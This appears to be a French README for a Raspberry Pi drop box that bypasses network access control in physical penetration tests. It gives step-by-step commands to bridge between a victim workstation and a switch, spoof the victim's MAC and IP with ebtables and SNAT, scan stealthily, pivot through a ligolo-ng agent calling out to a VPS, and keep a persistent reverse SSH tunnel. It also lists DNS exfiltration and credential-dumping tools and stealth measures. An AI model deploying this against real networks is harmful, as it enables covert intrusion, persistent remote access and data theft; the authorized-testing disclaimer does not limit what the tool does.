🔌 NAC Bypass Drop Box
> **Drop box autonome basée sur Raspberry Pi pour le contournement NAC (Network Access Control) en pentest physique.**
> 
> *Le Pi se branche entre un poste autorisé et le switch, apprend son identité réseau, puis devient invisible en se faisant passer pour la victime au niveau L2/L3.*

Basé sur le repo github (https://github.com/NeCr00/NAC-Bypass)
---
📋 Table des matières
Architecture
Composants
Prérequis matériels
Installation
Utilisation
Connectivité de secours
Outils embarqués
Kill Switch & Watchdog
Furtivité
Dépannage
Avertissement légal
---
🏗️ Architecture
```
┌─────────────┐      ┌─────────────┐      ┌─────────────┐      ┌─────────────┐
│   Gateway   │◄────►│   Switch    │◄────►│    Pi       │◄────►│  Workstation│
│192.168.1.254│      │   (NAC)     │ eth0 │  Kali ARM64 │ eth1 │  (Victime)  │
└─────────────┘      └─────────────┘      └──────┬──────┘      └─────────────┘
                                                 │
                                                 │ wlan0
                                                 ▼
                                          ┌─────────────┐
                                          │   VPS /     │
                                          │  Tailscale  │
                                          └─────────────┘
```
Flux de données
Phase d'apprentissage : le Pi crée un bridge temporaire `nacbr0` et écoute le trafic de la victime pour apprendre sa MAC, son IP et celles de la gateway.
Phase de masquerade : le Pi détruit le bridge temporaire et lance `nac_bypass.sh` qui :
Crée un bridge transparent `nacbr0` (eth0 ↔ eth1)
Installe des règles ebtables pour spoof la MAC source de la victime
Configure du SNAT pour que le trafic du Pi sorte avec l'IP de la victime
Laisse passer le trafic de la victime sans modification
---
🔧 Composants
Fichier	Rôle
`nac_bypass.sh`	Script principal de bypass (bridge + ebtables + SNAT) avec watchdog embarqué
`auto_nac.sh`	Wrapper automatique : apprentissage du trafic + lancement du bypass
`nac_watchdog.sh`	Kill-switch externe (service systemd) — obsolète, le watchdog est maintenant embarqué
`reverse-tunnel.service`	Tunnel SSH reverse permanent vers le VPS (backup Tailscale)
`nacbypass.service`	Service systemd pour auto-démarrage du bypass au boot
---
📦 Prérequis matériels
Raspberry Pi 4/5 (ou équivalent ARM64) sous Kali Linux ARM
2x adaptateurs USB-Ethernet (ou 1x onboard + 1x USB) — identifiés `eth0` et `eth1`
Câbles réseau (2 courts pour le bridge)
WiFi configuré (`wlan0`) — obligatoire pour le canal de management
Accès physique au poste victime et au switch
---
🚀 Installation
1. Cloner le repo
```bash
cd ~
git clone https://github.com/<ton-user>/nac-bypass-dropbox.git
cd nac-bypass-dropbox
```
2. Dépendances système
```bash
sudo apt update
sudo apt install -y bridge-utils ebtables iptables tcpdump nmap netexec   python3-impacket python3-ldapdomaindump bloodhound.py ligolo-ng
```
3. Configuration du bypass
```bash
chmod +x nac_bypass.sh auto_nac.sh

# Test manuel (apprentissage automatique)
sudo ./auto_nac.sh eth0 eth1 90

# Ou bypass manuel avec identité connue
sudo ./nac_bypass.sh -1 eth0 -2 eth1 -V <VICTIM_MAC> -W <VICTIM_IP>   -g <GATEWAY_MAC> -G <GATEWAY_IP> -v
```
4. Auto-démarrage systemd
```bash
sudo cp systemd/nacbypass.service /etc/systemd/system/
sudo systemctl daemon-reload
sudo systemctl enable nacbypass
```
Le bypass démarre automatiquement quand les deux câbles sont branchés (`ConditionPathExists` sur les fichiers `carrier` de `eth0` et `eth1`).
---
🎮 Utilisation
Lancer le bypass
```bash
sudo ./auto_nac.sh eth0 eth1 90
```
Le script :
Nettoie les anciennes configurations
Crée un bridge temporaire et écoute 90 secondes
Parse le trafic pour extraire MAC/IP de la victime et de la gateway
Détruit le bridge temporaire
Lance `nac_bypass.sh` avec les paramètres découverts
Le watchdog embarqué se lance automatiquement
Scanner depuis le Pi
```bash
# Ping la gateway
ping -I nacbr0 192.168.1.254

# Scan discret
sudo nmap -e nacbr0 -S 169.254.66.66 -Pn -sS -p 22,80,443,445 192.168.1.254

# Pivoting avec ligolo-ng
sudo ligolo-agent -connect <VPS_IP>:11601 -ignore-cert -retry
```
Arrêter proprement
```bash
# Ctrl+C dans le terminal du bypass
# → full_reset() nettoie ebtables, bridge, iptables, et tue le watchdog
```
---
🌐 Connectivité de secours
Tailscale (principal)
```bash
sudo tailscale up --ssh=false --accept-routes
# Accès : ssh orwell@100.117.97.80
```
> ⚠️ **Ne jamais activer `--ssh`** sur la drop box — cela impose un check web à chaque nouvelle source.
Reverse SSH (backup)
Tunnel permanent du Pi vers le VPS, indépendant du bypass :
```bash
# Sur le Pi
sudo systemctl enable --now reverse-tunnel

# Sur le VPS
ssh -p 2222 orwell@127.0.0.1
```
Le tunnel est forcé via `wlan0` (route statique vers le VPS) pour ne jamais transiter par le réseau cible.
---
🛠️ Outils embarqués
Outil	Usage
`nmap`	Scan réseau depuis le bridge
`netexec`	Enumération SMB/WinRM/LDAP
`bloodhound.py`	Collecte BloodHound (LDAP)
`python3-impacket`	Suite Impacket (psexec, secretsdump, etc.)
`ligolo-ng`	Pivoting VPN-like (TUN interface)
`tcpdump`	Capture de trafic sur `nacbr0`
`dnscat2` / `iodine`	Exfiltration DNS (fallback)
---
🚨 Kill Switch & Watchdog
Watchdog embarqué (`nac_bypass.sh`)
Intégré directement dans le script principal, il vérifie toutes les 30 secondes :
Le processus parent (`nac_bypass.sh`) est-il vivant ?
Le bridge `nacbr0` existe-t-il ?
Y a-t-il du trafic récent (compteurs RX passifs) ?
La table ARP contient-elle des entrées valides ?
Fallback : ping discret via `nacbr0` si tout est douteux
Si 4 échecs consécutifs (2 minutes) → `reboot -f` automatique.
Service systemd externe (optionnel)
```bash
sudo systemctl enable --now nacwatchdog
sudo tail -f /tmp/nac_watchdog.log
```
---
👻 Furtivité
Mesure	Commande
LED éteintes	`echo 0
HDMI off	`sudo tvservice -o`
Hostname discret	`sudo hostnamectl set-hostname "DESKTOP-7K2M9P3"`
MAC spoofée	ebtables remplace la MAC du Pi par celle de la victime
IP spoofée	SNAT fait sortir le trafic du Pi avec l'IP de la victime
> 💡 **Règle d'or** : le switch NAC ne voit jamais la MAC du Pi (`2c:cf:67:3e:53:a5`). Il ne voit que la MAC autorisée (`74:56:3c:32:20:9a`).
---
🐛 Dépannage
Le bypass plante et le Pi devient inaccessible
```bash
# Depuis le VPS (reverse SSH ou Tailscale)
ssh -p 2222 orwell@127.0.0.1

# Nettoyage d'urgence
sudo ip link set eth0 nomaster
sudo ip link set eth1 nomaster
sudo ip link del nacbr0
sudo ebtables -t nat -F
sudo ebtables -t broute -F
sudo iptables -F
sudo systemctl start NetworkManager
```
`sudo: unable to resolve host DESKTOP-7K2M9P3`
```bash
# Ajouter le hostname dans /etc/hosts
echo -e "127.0.1.1\tDESKTOP-7K2M9P3" | sudo tee -a /etc/hosts
```
Impossible d'installer un package Python
```bash
# Sur Kali, utiliser --break-system-packages ou apt
sudo apt install python3-<package>
# ou
sudo pip3 install <package> --break-system-packages
```
---
⚖️ Avertissement légal
Ce projet est destiné exclusivement à des tests d'intrusion autorisés et à des activités de Red Team légales.
L'utilisation de ces outils sur des réseaux sans autorisation explicite est illégale. Les auteurs ne sauraient être tenus responsables d'une utilisation malveillante.
---
📝 Crédits
NAC Bypass core : NeCr00/NAC-Bypass
Ligolo-ng : nicocha30/ligolo-ng
Wrapper & watchdog : Auto-learner + kill-switch custom
---
<p align="center">
  <i>Built for authorized physical penetration testing. Use responsibly.</i>
</p>
